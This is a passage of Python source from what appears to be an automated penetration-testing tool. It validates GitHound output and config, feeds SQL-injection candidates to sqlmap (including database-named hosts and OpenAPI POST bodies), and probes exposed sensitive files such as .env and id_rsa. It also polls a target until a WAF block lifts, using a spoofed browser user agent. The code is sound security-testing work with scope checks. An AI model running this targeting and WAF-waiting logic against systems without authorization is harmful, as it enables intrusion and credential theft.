        return None
    try:
        os.makedirs(findings_dir, exist_ok=True)
        return phase_manifest.write_coverage(findings_dir, list(_DEGRADED_CAPABILITIES))
    except OSError:
        return None


def _finalize_assessment(result: dict, findings_dir: str) -> None:
    """Consolidate coverage and fold one outcome for reports, CLI, and sessions.

    Keep the pre-write snapshot: writing this run's accumulator must not erase
    unresolved gaps on resume. Use the merged rows even if persistence fails,
    and never turn an existing failure back into a clean result.
    """
    core_broken = any(
        status in (PHASE_STATUS_FAILED, PHASE_STATUS_ABORTED,
                   PHASE_STATUS_ERROR, PHASE_STATUS_PARTIAL)
        for phase, status in (result.get("phase_status") or {}).items()
        if phase in {"recon", "scan"}
    )
    explicit_failure = (core_broken or result.get("success") is False
                        or result.get("assessment_status") == "inconclusive")
    prior_rows = []
    try:
        prior_rows = phase_manifest.collect_coverage(findings_dir)
        prior_bad = phase_manifest.assessment_status(
            findings_dir, coverage=prior_rows) == "inconclusive"
    except Exception as exc:
        _mark_degraded("coverage", f"could not read assessment coverage: {exc}")
        prior_bad = True

    # An autonomous step can fail before a subprocess records a manifest row
    # (for example, a Python exception). Persist that failure for the reporter,
    # not just in the return value or the saved autonomous session.
    if explicit_failure and not prior_bad and not _DEGRADED_CAPABILITIES:
        _mark_degraded("assessment", "a requested phase did not complete successfully")

    try:
        if write_coverage_json(findings_dir) is None:
            _mark_degraded("coverage", "could not persist assessment coverage")
    except Exception as exc:
        _mark_degraded("coverage", f"could not persist assessment coverage: {exc}")
    rows = prior_rows
    try:
        rows = phase_manifest.merge_coverage(findings_dir, prior_rows=prior_rows)
    except Exception as exc:
        _mark_degraded("coverage", f"could not consolidate assessment coverage: {exc}")
    try:
        persisted_bad = phase_manifest.assessment_status(
            findings_dir, coverage=rows) == "inconclusive"
    except Exception as exc:
        _mark_degraded("coverage", f"could not determine assessment status: {exc}")
        persisted_bad = True

    try:
        _update_phase_status(result, findings_dir, coverage_rows=rows)
    except Exception as exc:
        _mark_degraded("coverage", f"could not classify phase execution: {exc}")
        persisted_bad = True

    inconclusive = explicit_failure or prior_bad or persisted_bad or bool(_DEGRADED_CAPABILITIES)
    result["success"] = not inconclusive
    result["assessment_status"] = "inconclusive" if inconclusive else "complete"


# Strings that mean GitHound (and similar GitHub-secret scanners) printed a
# config/auth error instead of real results. The historical counter stripped
# lines starting with ``[!]`` and then reported the empty remainder as
# "0 results — clean", masking the fact that the scan never authenticated.
# Specific, low-false-positive signals — any ONE means the scan never authenticated
# or never reached GitHub (so it found nothing, regardless of what it printed).
_GITHOUND_ERROR_SIGNALS: tuple[str, ...] = (
    "config.yml was not found",
    "config.yaml was not found",
    "no github",          # "no GitHub tokens", "no GitHub credentials"
    "no api key",
    "no token",
    "authentication failed",
    "unauthorized",
    "rate limit",
    "could not authenticate",
    # v10.5.0 — git-hound v1.7.2 scrapes github.com/login for a CSRF token and
    # crashes on missing creds / network failure (its Go panic stack trace was
    # previously counted line-by-line as "results" → false CRITICAL).
    "error getting csrf token",
    "dial tcp",           # Go net-dial failure (login fetch never connected)
)
# Broad Go-crash strings that CAN legitimately appear inside a matched result
# snippet (e.g. Go source). A crash is only declared when a panic indicator
# co-occurs with a Go-runtime / git-hound stack marker — a real result won't have both.
_GITHOUND_PANIC_MARKERS: tuple[str, ...] = (
    "panic:", "runtime error", "nil pointer dereference",
    "segmentation violation", "signal sigsegv",
)
_GITHOUND_STACK_MARKERS: tuple[str, ...] = (
    "goroutine ", "git-hound", "grabcsrftoken", "github.com/tillson",
    "/internal/app/", "runtime.goexit", "created by ",
)


def _githound_output_is_error(text: str) -> bool:
    """True if GitHound output is a config/auth/crash failure rather than real results."""
    low = (text or "").lower()
    if any(sig in low for sig in _GITHOUND_ERROR_SIGNALS):
        return True
    # Go crash: a panic indicator AND a stack/tool marker must co-occur.
    if (any(m in low for m in _GITHOUND_PANIC_MARKERS)
            and any(s in low for s in _GITHOUND_STACK_MARKERS)):
        return True
    return False


# A config.yml that only carries a scaffolded placeholder (or no credential at
# all) makes git-hound v1.7.2 try a github.com login and crash. Treat these as
# "not configured" and skip the run rather than feeding it a guaranteed crash.
# Placeholders are matched at the VALUE level by exact/prefix/bracket form (NOT
# substring-anywhere), so a real token that merely contains "todo"/"xxxx" is kept.
_GITHOUND_CRED_FIELDS: tuple[str, ...] = (
    "github_access_tokens", "github_tokens",            # list forms
    "github_access_token", "github_token",              # scalar forms
    "github_username", "github_password",
)
_GITHOUND_PLACEHOLDER_EXACT: frozenset = frozenset({
    "xxxx", "todo", "changeme", "placeholder", "example", "example_token",
    "your_token", "token", "none", "null", "username", "password",
})
_GITHOUND_PLACEHOLDER_PREFIXES: tuple[str, ...] = (
    "replace_with", "replace-with", "your_", "your-", "changeme",
    "placeholder", "example_token", "xxxxxxxx",
)


def _is_githound_placeholder(value: str) -> bool:
    """True if a single credential value is empty or an obvious placeholder."""
    s = (value or "").strip().strip("'\"").lower()
    if not s:
        return True
    if s.startswith("<") and s.endswith(">"):     # <token>, <your-token>
        return True
    if s in _GITHOUND_PLACEHOLDER_EXACT:
        return True
    return any(s.startswith(p) for p in _GITHOUND_PLACEHOLDER_PREFIXES)


def _githound_cred_values(text: str) -> list:
    """Extract candidate credential VALUES from a git-hound config.yml.

    Prefers a real YAML parse (which strips inline comments and resolves list/empty
    forms); falls back to a comment-stripped line scan when PyYAML is unavailable.
    """
    vals: list = []
    data = None
    try:
        import yaml as _yaml
        data = _yaml.safe_load(text)
    except Exception:
        data = None
    if isinstance(data, dict):
        for key in _GITHOUND_CRED_FIELDS:
            v = data.get(key)
            if isinstance(v, str):
                vals.append(v)
            elif isinstance(v, (list, tuple)):
                vals.extend(x for x in v if isinstance(x, (str, int)))
        return [str(v) for v in vals]
    # Fallback: comment-stripped line scan (no PyYAML).
    cur_is_cred_list = False
    for raw in text.splitlines():
        line = raw.split(" #", 1)[0].rstrip()          # strip inline YAML comment
        if not line.strip() or line.lstrip().startswith("#"):
            continue
        stripped = line.strip()
        if stripped.startswith("- "):                   # list item under a cred field
            if cur_is_cred_list:
                vals.append(stripped[2:].strip())
            continue
        if ":" in stripped:
            key, _, val = stripped.partition(":")
            key = key.strip().lower()
            cur_is_cred_list = key in _GITHOUND_CRED_FIELDS and not val.strip()
            if key in _GITHOUND_CRED_FIELDS and val.strip():
                v = val.strip()
                if v.startswith("[") and v.endswith("]"):   # inline list
                    vals.extend(x.strip() for x in v[1:-1].split(",") if x.strip())
                else:
                    vals.append(v)
        else:
            cur_is_cred_list = False
    return vals


def _githound_config_ready(candidates) -> bool:
    """True only if some candidate config.yml exists AND carries at least one
    non-empty, non-placeholder GitHub credential value. Guards against running
    git-hound into a nil-pointer crash on a missing/placeholder/empty config
    (live engagement run, 2026-06-16)."""
    for p in candidates:
        try:
            if not os.path.isfile(p):
                continue
            text = _read_text(p)
        except Exception:
            continue
        for v in _githound_cred_values(text):
            if not _is_githound_placeholder(v):
                return True
    return False


def _githound_config_candidates() -> list:
    """Locations git-hound (and our readiness pre-check) look for config.yml."""
    return [
        os.path.join(os.getcwd(), "config.yml"),
        os.path.join(HOME, ".githound", "config.yml"),
        os.path.join(HOME, "git-hound", "config.yml"),
    ]


# ── sqlmap candidate hygiene (v9.24 audit-fix) ─────────────────────────────────
# Placeholder tokens left in URLs by crawlers/paramspider that sqlmap can't use
# as a real value (e.g. ``?d=FUZZ&t=FUZZ``). Substituted with a benign ``1`` so
# sqlmap has a baseline value to mutate; if substitution can't help (the whole
# value IS the placeholder and nothing else), the URL is dropped.
_SQLMAP_PLACEHOLDER_TOKENS: tuple[str, ...] = ("FUZZ", "PLACEHOLDER", "XXXXX", "{{", "}}")

# Candidate URL path segments that are useless for SQLi — ASP.NET resource
# handlers serve static, signed, cached blobs; sqlmap burns minutes for nothing.
_SQLMAP_PATH_DENYLIST: tuple[str, ...] = (
    "webresource.axd", "scriptresource.axd",
)


def _substitute_fuzz_placeholders(url: str) -> str:
    """Replace crawler placeholder tokens in a URL's query values with ``1``.

    ``?d=FUZZ&t=FUZZ`` → ``?d=1&t=1``. Case-insensitive on the token. Leaves
    URLs without placeholders untouched.
    """
    if not url:
        return url
    out = url
    for tok in _SQLMAP_PLACEHOLDER_TOKENS:
        if tok.lower() in out.lower():
            out = _re_module.sub(_re_module.escape(tok), "1", out, flags=_re_module.IGNORECASE)
    return out


def _is_denylisted_sqlmap_candidate(url: str) -> bool:
    """True if URL targets an ASP.NET resource handler (no SQLi surface)."""
    low = (url or "").lower()
    return any(seg in low for seg in _SQLMAP_PATH_DENYLIST)


def _sanitize_sqlmap_candidates(candidates: list[str]) -> list[str]:
    """Drop denylisted handlers and substitute FUZZ→1; preserve order, dedupe."""
    cleaned: list[str] = []
    seen: set[str] = set()
    for c in candidates:
        if not c or _is_denylisted_sqlmap_candidate(c):
            continue
        fixed = _substitute_fuzz_placeholders(c)
        # If a placeholder token remains after substitution attempts, skip it.
        if any(tok.lower() in fixed.lower() for tok in _SQLMAP_PLACEHOLDER_TOKENS):
            continue
        if fixed in seen:
            continue
        seen.add(fixed)
        cleaned.append(fixed)
    return cleaned


# v9.24 audit-fix (finding D): HTTP statuses that mean "host is up, keep the
# candidate". An auth-gated parameterized endpoint answers 401/403 unauthenticated
# and 405 to HEAD — those are exactly the high-value targets the later
# cookie-aware sqlmap run should probe. Only a 404/410 (resource gone) is a true
# "dead candidate"; every other server response proves the host is reachable.
_DEAD_HTTP_CODES: frozenset[int] = frozenset({404, 410})


def _wait_for_block_lift(max_wait: int = 600, interval: int = 30) -> bool:
    """Poll the primary target until it answers again after a TARGET BLOCKED.

    A WAF/firewall null-route (e.g. Palo Alto threat-prevention) lifts after a
    fixed window. Without this wait, every phase that runs immediately after
    the block burns its retries against a dead IP, marks all candidates
    unreachable, and reports false-negative "0 findings" for the rest of the
    run (observed 2026-12-08: post_params ConnectTimeoutError ×5 and sqlmap
    preflight "all GET candidates unreachable" ran during the block window and
    gave up, while the target itself recovered within ~6 minutes).

    Returns True once the target answers with ANY HTTP status — a null-route
    drops SYNs, so any response means the block has lifted — False if it never
    lifts within max_wait seconds.
    """
    target = _PRIMARY_TARGET
    if not target:
        log("warn", "TARGET BLOCKED but no primary target pinned — cannot wait for block lift")
        return False
    url = target if "://" in target else f"https://{target}"
    deadline = time.time() + max_wait
    attempt = 0
    while time.time() < deadline:
        attempt += 1
        try:
            import urllib.request
            import urllib.error
            req = urllib.request.Request(url, headers={
                "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                              "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
            })
            try:
                with urllib.request.urlopen(req, timeout=10) as resp:
                    code = resp.getcode()
            except urllib.error.HTTPError as e:
                code = e.code  # the server answered — the null-route has lifted
            log("ok", f"Block lift confirmed — {url} answered HTTP {code} after "
                      f"{attempt} probe(s); resuming at post-block rate")
            return True
        except Exception:
            pass
        log("warn", f"Target still blocked (probe {attempt}); retrying in {interval}s "
                    f"(waiting up to {max_wait}s for the WAF null-route to lift)...")
        time.sleep(interval)
    log("warn", f"Block did NOT lift within {max_wait}s — later phases may still "
                "report false-negative 'unreachable / 0 findings'")
    return False


def _url_reachable(url: str, timeout: int = 8, cookies: str = "", *, allowed_hosts=None) -> bool:
    """Lightweight reachability preflight: True if the host responds at all.

    A SQLi candidate is "reachable" whenever the server answers — including
    auth-gated 401/403 and method-not-allowed 405 — because the later
    cookie-aware sqlmap run can still probe it (and authentication may unlock it).
    Only HARD failures drop the candidate:

      * network-level errors (connection refused / timeout / DNS failure)
      * an explicit ``404``/``410`` (the resource genuinely does not exist)

    finding D: previously this returned False for 401/403/405 and every other
    4xx/5xx, silently discarding authenticated parameterized endpoints before
    sqlmap ever saw them. ``cookies`` is threaded into the probe so a session
    that has already authenticated sees the real (200) response.
    """
    import urllib.request
    import urllib.error

    if allowed_hosts is not None:
        from scoped_http import get, ScopeError
        try:
            response = get(url, allowed_hosts, timeout=timeout, max_body=0,
                           headers={"Cookie": cookies} if cookies else None)
            return response.status_code not in _DEAD_HTTP_CODES
        except ScopeError:
            # An in-scope redirect response proves reachability without
            # authorizing the destination. sqlmap must also ignore redirects.
            return _url_in_exact_allowed_hosts(url, allowed_hosts)
        except Exception:
            return False

    def _probe(method: str) -> bool | None:
        try:
            headers = {"User-Agent": "hunt.py/1.0"}
            if cookies:
                headers["Cookie"] = cookies
            req = urllib.request.Request(url, method=method, headers=headers)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                code = getattr(resp, "status", None) or resp.getcode()
                # 2xx/3xx — host up and serving (3xx-to-login still means up).
                return 200 <= int(code) < 400
        except urllib.error.HTTPError as e:
            # The server responded with an error status — the host is UP.
            # Only 404/410 means the candidate itself is dead. 401/403/405 and
            # every other 4xx/5xx keep the candidate (auth-gated / WAF / 5xx
            # are all worth probing). 405/501 to HEAD → retry with GET first.
            if e.code in (405, 501):
                return None  # signal "retry with GET"
            return e.code not in _DEAD_HTTP_CODES
        except Exception:
            # Network-level failure (connrefused / timeout / DNS) — host down.
            return False

    res = _probe("HEAD")
    if res is None:
        # HEAD returned 405/501 — retry with GET. If GET *also* returns
        # 405/501 (some endpoints reject both), the host still responded, so
        # treat it as reachable (finding D: method-not-allowed != dead).
        res = _probe("GET")
        if res is None:
            return True
    return bool(res)


def _filter_reachable_candidates(candidates: list[str], *,
                                 limit: int | None = None,
                                 timeout: int = 8,
                                 cookies: str = "", allowed_hosts=None) -> tuple[list[str], int]:
    """Return (reachable_subset, dead_count). Probes at most ``limit`` URLs.

    ``cookies`` is threaded into each preflight probe so auth-gated endpoints
    are judged against the authenticated response (finding D).
    """
    reachable: list[str] = []
    dead = 0
    probe_set = candidates[:limit] if limit else candidates
    for c in probe_set:
        # Only forward ``cookies`` when set, so callers/tests that monkeypatch
        # ``_url_reachable`` with the legacy ``(u, timeout=...)`` signature keep
        # working on the no-cookie path (backward compatibility).
        if allowed_hosts is not None:
            ok = _url_reachable(c, timeout=timeout, cookies=cookies, allowed_hosts=allowed_hosts)
        elif cookies:
            ok = _url_reachable(c, timeout=timeout, cookies=cookies)
        else:
            ok = _url_reachable(c, timeout=timeout)
        if ok:
            reachable.append(c)
        else:
            dead += 1
    return reachable, dead


# Hostname tokens that indicate a database tier — the highest-value SQLi
# surface. db-named in-scope hosts are seeded as sqlmap candidates (v9.24).
_DB_HOST_TOKENS: tuple[str, ...] = (
    "mssql", "mysql", "postgres", "postgresql", "oracle", "mariadb",
    "mongodb", "mongo", "redis", "db", "database", "sql", "rds", "dbserver",
)


def _is_db_named_host(url_or_host: str) -> bool:
    """True if the URL/host's *hostname* contains a database-tier token.

    Matches on dot/dash-delimited labels (``db.example.com``, ``mysql-prod``)
    so ``feedback.example.com`` is NOT matched on the substring "db".
    """
    raw = (url_or_host or "").strip()
    if not raw:
        return False
    host = raw
    if "://" in raw:
        host = urlsplit(raw).netloc or raw
    host = host.split("@")[-1].split(":")[0].lower()  # strip creds + port
    labels: list[str] = []
    for label in host.split("."):
        labels.extend(label.split("-"))
        labels.extend(label.split("_"))

    def _label_is_db(label: str) -> bool:
        # Exact token match, or a token followed by a numeric suffix
        # (``mssql01``, ``db1``, ``mysql02``) — but NOT a substring match, so
        # ``feedback`` (contains "db") and ``www`` are excluded.
        for tok in _DB_HOST_TOKENS:
            if label == tok:
                return True
            if label.startswith(tok) and label[len(tok):].isdigit():
                return True
        return False

    return any(_label_is_db(label) for label in labels)


def _collect_db_named_candidates(recon_dir: str, *, limit: int = 10) -> list[str]:
    """Seed db-named in-scope live hosts as sqlmap candidate URLs.

    Reads ``live/urls.txt`` (falls back to ``urls/live_hosts.txt``) and returns
    URLs whose hostname matches a database-tier token. These rarely carry a
    query string, so the standard aggregator silently dropped them.
    """
    seen: set[str] = set()
    out: list[str] = []
    for fname in (os.path.join(recon_dir, "live", "urls.txt"),
                  os.path.join(recon_dir, "urls", "live_hosts.txt")):
        for url in _collect_urls_from_file(fname, limit=500):
            if not _is_db_named_host(url):
                continue
            if url in seen:
                continue
            seen.add(url)
            out.append(url)
            if len(out) >= limit:
                return out
    return out


def _glob_results_csvs(sqli_dir: str) -> list[str]:
    """All sqlmap ``results-*.csv`` files in ``sqli_dir``.

    v7.1.10 — sqlmap writes CSV summaries on each invocation; scanning
    them gives a reliable "was anything injectable" signal regardless of
    whether stdout was captured cleanly by ``run_cmd``.
    """
    import glob as _glob
    return _glob.glob(os.path.join(sqli_dir, "results-*.csv"))


def _collect_openapi_post_endpoints(
    recon_dir: str,
    *,
    limit: int = 30,
    allowed_hosts: set[str] | None = None,
) -> list[dict]:
    """Extract ``{url, method, json_body}`` for every POST/PUT/PATCH operation
    api_audit.py has already discovered in ``recon_dir/api_specs/``.

    Two parse paths (v7.1.7):

    1. **Primary** — ``operations.json`` (list of pre-parsed op dicts).
       api_audit.py writes this with ``{method, path, sample_url,
       parameters, requires_auth, ...}`` already extracted across every
       spec it found. Cheaper + correct — no need to re-walk specs.

    2. **Fallback** — raw OpenAPI/Swagger spec files saved as
       ``<host>_<hash>.json``. Only used when ``operations.json`` is
       absent; skips files that aren't actually spec dicts (the other
       ``*.json`` artefacts in the dir — ``discovered_specs.json``,
       ``unauth_findings.json`` — are both lists, which in v7.1.6 caused
       ``AttributeError: 'list' object has no attribute 'get'`` and
       crashed the whole SQLMAP phase).

    The body-schema walker is intentionally dumb — it generates a flat
    ``"test"`` value for every property so sqlmap has material to fuzz.
    Pinning a richer schema walk would be nice but "param-present" is all
    the boolean-blind detection actually needs.
    """
    import glob as _glob

    specs_dir = os.path.join(recon_dir, "api_specs")
    if not os.path.isdir(specs_dir):
        return []

    endpoints: list[dict] = []
    seen_targets: set[tuple[str, str]] = set()

    def _sample_body(schema, definitions):
        # Follow a single $ref hop. Anything deeper falls through to an
        # empty object — sqlmap still gets "something" to inject into.
        if not isinstance(schema, dict):
            return {}
        if "$ref" in schema:
            ref = schema["$ref"].split("/")[-1]
            schema = definitions.get(ref, {}) if isinstance(definitions, dict) else {}
            if not isinstance(schema, dict):
                return {}
        props = schema.get("properties") or {}
        if isinstance(props, dict) and props:
            return {name: "test" for name in props}
        return {}

    # v7.1.9 — pre-load every raw OpenAPI spec in the dir into an index
    # keyed by (path, method). api_audit.py's ``operations.json`` drops
    # the body schema (it only remembers ``in:body`` / ``name:body``),
    # which is useless to sqlmap — we need the real property names so
    # ``--data='{"username":"…","password":"…"}'`` actually reaches the
    # injectable field. The raw specs DO carry the schema via ``$ref``,
    # so index them up front and look up body params per operation.
    _spec_op_index: dict[tuple[str, str], dict] = {}
    for spec_path in _glob.glob(os.path.join(specs_dir, "*.json")):
        base = os.path.basename(spec_path)
        if base in ("discovered_specs.json", "operations.json",
                    "unauth_findings.json"):
            continue
        try:
            raw_spec = json.load(open(spec_path))
        except Exception:
            continue
        if not isinstance(raw_spec, dict) or "paths" not in raw_spec:
            continue
        defs = raw_spec.get("definitions") or {}
        if not defs:
            defs = (raw_spec.get("components") or {}).get("schemas") or {}
        for op_path, ops_dict in (raw_spec.get("paths") or {}).items():
            if not isinstance(ops_dict, dict):
                continue
            for m, meta in ops_dict.items():
                if isinstance(meta, dict):
                    _spec_op_index[(op_path, m.lower())] = {
                        "meta": meta, "definitions": defs,
                    }

    def _body_from_spec(path: str, method: str) -> dict:
        """Resolve the ``$ref`` body schema for ``(path, method)``."""
        entry = _spec_op_index.get((path, method.lower()))
        if not entry:
            return {}
        meta, defs = entry["meta"], entry["definitions"]
        # Swagger 2.0 ``parameters[in=body]`` + OpenAPI 3 ``requestBody.content``.
        for p in (meta.get("parameters") or []):
            if isinstance(p, dict) and p.get("in") == "body":
                return _sample_body(p.get("schema") or {}, defs)
        if isinstance(meta.get("requestBody"), dict):
            rb = meta["requestBody"].get("content") or {}
            for _ct, val in rb.items():
                if isinstance(val, dict):
                    body = _sample_body(val.get("schema") or {}, defs)
                    if body:
                        return body
        # formData fallback (non-JSON multipart/urlencoded APIs)
        form = {p.get("name"): "test"
                for p in (meta.get("parameters") or [])
                if isinstance(p, dict)
                and p.get("in") == "formData"
                and p.get("name")}
        return form

    # ── Path 1: operations.json (api_audit.py's pre-parsed output) ─────
    ops_json = os.path.join(specs_dir, "operations.json")
    if os.path.isfile(ops_json):
        try:
            ops = json.load(open(ops_json))
        except Exception:
            ops = []
        if isinstance(ops, list):
            for op in ops:
                if not isinstance(op, dict):
                    continue
                method = str(op.get("method", "")).upper()
                if method not in ("POST", "PUT", "PATCH"):
                    continue
                url = op.get("sample_url") or op.get("url") or ""
                if not url.startswith(("http://", "https://")):
                    continue
                if (allowed_hosts is not None
                        and not _url_in_exact_allowed_hosts(url, allowed_hosts)):
                    continue
                key = (method, url)
                if key in seen_targets:
                    continue
                # v7.1.9 — resolve body schema from the raw spec first; it has
                # the $ref expansion that operations.json dropped.
                body = _body_from_spec(op.get("path", ""), method)
                # Legacy fallback: operations.json parameters flat listing
                # (unlikely to have body field names, but cheap to try).
                if not body:
                    for p in (op.get("parameters") or []):
                        if isinstance(p, dict) and p.get("in") in ("body", "formData"):
                            name = p.get("name") or ""
                            if name and name != "body":
                                body[name] = "test"
                if not body:
                    body = {"test": "1"}
                endpoints.append({
                    "url": url,
                    "method": method,
                    "json_body": body,
                })
                seen_targets.add(key)
                if len(endpoints) >= limit:
                    return endpoints

    # ── Path 2: raw spec files (only if operations.json was empty) ─────
    if endpoints:
        return endpoints

    for path in sorted(_glob.glob(os.path.join(specs_dir, "*.json"))):
        if os.path.basename(path) in (
            "discovered_specs.json",   # list of meta dicts, not a spec
            "unauth_findings.json",    # list
            "operations.json",         # already consumed above
        ):
            continue
        try:
            spec = json.load(open(path))
        except Exception:
            continue
        # Defensive: skip any payload that isn't an OpenAPI-shaped dict.
        # The v7.1.7 AttributeError came from exactly this.
        if not isinstance(spec, dict) or "paths" not in spec:
            continue
        host = spec.get("host") or ""
        base_path = spec.get("basePath") or ""
        schemes_val = spec.get("schemes")
        scheme = schemes_val[0] if isinstance(schemes_val, list) and schemes_val else "https"
        defs = spec.get("definitions") or {}
        if not host and isinstance(spec.get("servers"), list) and spec["servers"]:
            server0 = spec["servers"][0]
            if isinstance(server0, dict):
                from urllib.parse import urlparse as _up
                p = _up(server0.get("url", ""))
                if p.netloc:
                    host = p.netloc
                    base_path = p.path or ""
                    scheme = p.scheme or scheme
        defs = defs or ((spec.get("components") or {}).get("schemas") or {})

        for op_path, ops in (spec.get("paths") or {}).items():
            if not isinstance(ops, dict):
                continue
            for method, meta in ops.items():
                if not isinstance(meta, dict):
                    continue
                if method.lower() not in ("post", "put", "patch"):
                    continue
                full = f"{scheme}://{host}{base_path}{op_path}"
                if (allowed_hosts is not None
                        and not _url_in_exact_allowed_hosts(full, allowed_hosts)):
                    continue
                key = (method.lower(), full)
                if key in seen_targets:
                    continue
                body = {}
                for p in (meta.get("parameters") or []):
                    if isinstance(p, dict) and p.get("in") == "body":
                        body = _sample_body(p.get("schema") or {}, defs)
                        break
                if not body and isinstance(meta.get("requestBody"), dict):
                    rb = meta["requestBody"].get("content") or {}
                    for _ct, val in rb.items():
                        if isinstance(val, dict):
                            body = _sample_body(val.get("schema") or {}, defs)
                            if body:
                                break
                endpoints.append({
                    "url": full,
                    "method": method.upper(),
                    "json_body": body,
                })
                seen_targets.add(key)
                if len(endpoints) >= limit:
                    return endpoints
    return endpoints


def _load_json(path: str, default):
    if not os.path.isfile(path):
        return default
    try:
        with open(path) as fh:
            return json.load(fh)
    except Exception:
        return default


def _write_json(path: str, data: dict) -> None:
    # v10.6.0 — atomic write (temp+fsync+rename, see storage.py): an interrupted
    # scan can no longer truncate target_state.json into a corrupt half-write that
    # poisons the next resume. Same signature, so all callers upgrade transparently.
    # Guarded: falls back to the plain write if storage.py is absent (partial deploy).
    os.makedirs(os.path.dirname(path), exist_ok=True)
    try:
        import storage
        storage.atomic_write_json(path, data, mode=0o644)
    except ImportError:
        with open(path, "w") as fh:
            json.dump(data, fh, indent=2)


def _target_state_path(domain: str) -> str:
    return os.path.join(TARGETS_DIR, domain, "target_state.json")


def _default_target_state(domain: str) -> dict:
    return {
        "target": domain,
        "created_at": datetime.now().isoformat(timespec="seconds"),
        "updated_at": datetime.now().isoformat(timespec="seconds"),
        "last_session_id": None,
        "waf_hosts": [],
        "rate_limit_hint": None,
        "reported_finding_hashes": [],
        "historical_cve_hits": {},
        "known_exposed_paths": {},
    }


def _load_target_state(domain: str) -> dict:
    state = _load_json(_target_state_path(domain), _default_target_state(domain))
    if not isinstance(state, dict):
        state = _default_target_state(domain)
    state.setdefault("target", domain)
    state.setdefault("created_at", datetime.now().isoformat(timespec="seconds"))
    state.setdefault("updated_at", datetime.now().isoformat(timespec="seconds"))
    state.setdefault("last_session_id", None)
    state.setdefault("waf_hosts", [])
    state.setdefault("rate_limit_hint", None)
    state.setdefault("reported_finding_hashes", [])
    state.setdefault("historical_cve_hits", {})
    state.setdefault("known_exposed_paths", {})
    return state


def _save_target_state(domain: str, state: dict) -> None:
    state["target"] = domain
    state["updated_at"] = datetime.now().isoformat(timespec="seconds")
    _write_json(_target_state_path(domain), state)


def _normalize_base_url(url: str) -> str:
    parsed = urlsplit((url or "").strip())
    if not parsed.scheme or not parsed.netloc:
        return ""
    return f"{parsed.scheme}://{parsed.netloc}"


def _extract_urls(text: str) -> list[str]:
    return [
        match.rstrip('\'"),]}')
        for match in re.findall(r'https?://[^\s<>"\']+', text or "")
    ]


def _looks_textual_content_type(content_type: str, body: bytes = b"") -> bool:
    """Check if content is text-like. Falls back to Magika when header is ambiguous."""
    lowered = (content_type or "").lower()
    if any(token in lowered for token in (
        "javascript", "json", "text/plain", "text/html", "text/xml",
        "application/xml",
    )):
        return True
    # Header says binary/octet-stream or missing — let Magika decide from body
    if body and lowered in ("application/octet-stream", ""):
        try:
            from file_classifier import get_classifier
            return get_classifier().is_text_like(body)
        except Exception:
            pass  # Magika not installed — fall back to header-only
    return False


# A path whose extension implies a structured/config/data file (.json/.env/.yaml/...) whose kind is
# NOT HTML. If such a path answers with a text/html body it is an SPA/CDN soft-404 (index.html served
# for every path), not the actual file — so it must not be reported as a propagated sensitive
# exposure. (a 2026-08-09 engagement: an SPA host served index.html for /openapi.json, which
# satisfied 200 + textual content-type and became a fabricated HIGH "Sensitive Data Exposure".)
_STRUCTURED_FILE_EXT_RE = re.compile(
    r'\.(?:json|ya?ml|env|xml|ini|toml|conf|config|cfg|properties|sql|bak|dump|pem|key|npmrc|htpasswd)'
    r'(?:$|[?#/])', re.I)


def _propagated_soft404(path_value: str, content_type: str) -> bool:
    """True when a config/data path (.json/.env/.yaml/…) answered with a text/html body — an
    SPA/CDN catch-all soft-404, not the real file. Such a hit must not become a [PROPAGATED]
    exposure finding."""
    return bool(_STRUCTURED_FILE_EXT_RE.search(path_value or "")) and \
        "html" in (content_type or "").lower()


def _propagatable_exposed_path(path_value: str) -> bool:
    """Only propagate exact file-like exposure paths, never generic admin directories."""
    path = (path_value or "").split("?", 1)[0].split("#", 1)[0]
    if not path or path.endswith("/"):
        return False
    name = path.rsplit("/", 1)[-1].lower()
    return bool(_STRUCTURED_FILE_EXT_RE.search(path)) or name in {
        ".env", ".git", ".npmrc", ".htaccess", ".htpasswd", "web.config",
        "dockerfile", "id_rsa", "authorized_keys",
    }


def _probe_url_headers(url: str, timeout: int = 6) -> tuple[int, str]:
    try:
        # Fork-safe (macOS Network.framework atfork SIGSEGV): posix_spawn, not run() fork().
        res = run_capture(
            ["curl", "-sk", "-o", "/dev/null", "-D", "-", "--max-time", str(timeout), url],
            shell=False, merge_stderr=False, timeout=timeout + 2,
        )
    except Exception:
        return 0, ""

    status = 0
    content_type = ""
    for line in (res["stdout"] or "").splitlines():
        if line.upper().startswith("HTTP/"):
            parts = line.split()
            if len(parts) >= 2 and parts[1].isdigit():
                status = int(parts[1])
        elif line.lower().startswith("content-type:"):
            content_type = line.split(":", 1)[1].strip()
    return status, content_type


def _classify_exposed_file(url: str, domain: str, session_id: str | None = None,
                           timeout: int = 6) -> str | None:
    """Download first 8KB of an exposed URL and classify with Magika.

    Returns a finding line if an executable/dangerous file type is detected,
    or None if the file is benign or Magika is unavailable.
    """
    try:
        from file_classifier import get_classifier
    except ImportError:
        return None

    import tempfile
    # Fork-safe (macOS Network.framework atfork SIGSEGV): launch via posix_spawn. curl writes the
    # body to a temp FILE (not a pipe) so we read raw BYTES — run_capture decodes to text, which
    # would corrupt the magic bytes Magika classifies on.
    tmp_path = None
    try:
        fd, tmp_path = tempfile.mkstemp(prefix="vik_exposed_", suffix=".bin")
        os.close(fd)
        run_capture(
            ["curl", "-sk", "--max-time", str(timeout), "-r", "0-8191", "-o", tmp_path, url],
            shell=False, merge_stderr=False, timeout=timeout + 2,
        )
        with open(tmp_path, "rb") as _fh:
            body = _fh.read()
    except Exception:
        return None
    finally:
        if tmp_path:
            try:
                os.unlink(tmp_path)
            except OSError:
                pass

    if not body or len(body) < 16:
        return None

    try:
        fc = get_classifier()
        result = fc.classify_bytes(body)
    except Exception:
        return None

    if result.risk_tier == "critical":
        return (f"[CRITICAL] Executable file exposed: {url} "
                f"→ true type: {result.true_type} ({result.mime}, "
                f"confidence: {result.confidence:.0%})")
    elif result.risk_tier == "high" and result.mismatch:
        return (f"[HIGH] Suspicious file type mismatch: {url} "
                f"→ true type: {result.true_type} ({result.mime}), "
                f"claimed: {result.claimed_mime or 'unknown'}")
    return None


def _update_known_exposed_paths_from_file(state: dict, path: str) -> None:
    if not os.path.isfile(path):
        return
    known = state.setdefault("known_exposed_paths", {})
    try:
        content = open(path, errors="ignore").read()
    except OSError:
        return
    for url in _extract_urls(content):
        parsed = urlsplit(url)
        if not parsed.path or parsed.path == "/":
            continue
        hosts = set(known.get(parsed.path, []))
